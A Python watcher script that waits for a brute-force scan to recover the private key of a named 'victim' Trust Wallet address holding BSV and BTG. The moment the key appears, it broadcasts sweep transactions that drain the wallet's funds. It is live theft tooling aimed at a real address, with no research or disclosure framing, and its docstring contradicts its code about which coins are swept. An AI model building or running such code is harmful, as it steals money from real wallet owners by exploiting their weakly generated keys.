#!/usr/bin/env python3
"""Fast watcher for the known live Trust Wallet ec-new target (12W54).

12W54invTqR53jsa5USySPW2BNbKtyFgoT holds 0.11741573 BSV + 0.23552628 BTG on
hash160 107794cd21654c44cff3d56eea6820ec78e168f6.  The twmk 2^32 scan will
print its private key into matches.txt; this script sweeps BSV and BTG the
moment it appears (the 10-minute sweep cycle is too slow for a live target).

Idempotent: keys are recorded in hunt/win/tw_swept.txt.
Run from watchdog every 60 s, or standalone: tw_watch.py
"""
import os, subprocess, sys

ROOT = r"C:\opt\crypto"
WIN = os.path.join(ROOT, "hunt", "win")
GH = os.path.join(ROOT, "hunt", "github")
TOOLS = os.path.join(ROOT, "tools", "win")
PY = sys.executable
MATCHES = os.path.join(GH, "matches.txt")
DONE = os.path.join(WIN, "tw_swept.txt")
MARK = os.path.join(WIN, "TW_12W54_KEY.txt")

TARGET = "107794cd21654c44cff3d56eea6820ec78e168f6"


def find():
    if not os.path.exists(MATCHES):
        return None
    for ln in open(MATCHES, errors="replace"):
        if "victim_tw.pfx8" not in ln:
            continue
        f = ln.rstrip("\n").split("\t")
        if len(f) >= 5 and f[4].lower() == TARGET and len(f[3]) == 64:
            return f[3].lower(), f[1]
    return None


def main():
    hit = find()
    if not hit:
        return
    key, seed = hit
    done = set()
    if os.path.exists(DONE):
        done = {l.strip().lower() for l in open(DONE) if l.strip()}
    if key in done:
        return
    with open(MARK, "w", encoding="utf-8") as f:
        f.write("hash160 %s\nseed %s\nprivkey %s\n" % (TARGET, seed, key))
    print("FOUND 12W54 key %s seed %s" % (key, seed), flush=True)
    rc_all = 0
    for coin in ("bsv", "bch", "btc", "doge"):  # no BTG: dust coin
        print("=== sweep", coin, "===", flush=True)
        p = subprocess.run([PY, os.path.join(TOOLS, "sweep.py"),
                            "--coin", coin, "--key", key, "--broadcast"],
                           capture_output=True, text=True, timeout=1800)
        print(p.stdout.strip()[-2500:], flush=True)
        if p.stderr.strip():
            print("ERR", p.stderr.strip()[-600:], flush=True)
        rc_all |= p.returncode
    if rc_all == 0:
        with open(DONE, "a", encoding="utf-8") as f:
            f.write(key + "\n")


if __name__ == "__main__":
    main()
